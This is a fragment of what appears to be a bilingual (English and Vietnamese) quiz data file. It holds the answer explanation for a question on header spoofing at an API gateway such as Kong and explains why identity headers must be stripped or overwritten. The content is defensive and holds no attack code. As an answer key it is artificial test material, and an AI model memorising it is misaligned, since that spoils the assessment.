            "explanation": "B is right: header spoofing is a classic trust-boundary bug whenever backend services trust identity headers asserted by the gateway — the gateway must always delete or overwrite identity headers from external requests using the verified consumer, and backend ports must not be directly reachable. On a real Kong instance, authentication plugins like key-auth automatically overwrite X-Consumer-* headers after verifying the caller; however, any custom identity headers you define yourself must still be stripped explicitly (for example, with the request-transformer plugin). C is the most tempting wrong option: raw proxy forwarding never rejects spoofed custom headers unless you explicitly sanitize and overwrite them.|||B đúng: giả mạo header (header spoofing) là lỗi ranh giới tin cậy kinh điển khi service phía sau tin vào header danh tính do gateway gắn — gateway luôn phải xoá hoặc ghi đè các header danh tính từ request bên ngoài bằng đúng consumer đã xác thực, đồng thời chặn truy cập thẳng vào cổng service nội bộ. Trên Kong thật, plugin xác thực như key-auth tự ghi đè các header X-Consumer-* sau khi xác thực; còn các header danh tính do bạn tự đặt tên thì vẫn phải tự xoá (vd bằng plugin request-transformer). C là bẫy dễ nhầm nhất: proxy chuyển tiếp nguyên văn req.headers không bao giờ tự từ chối header giả nếu bạn không chủ động làm sạch và ghi đè."
          }
        ]
      },
    },
  ],
};
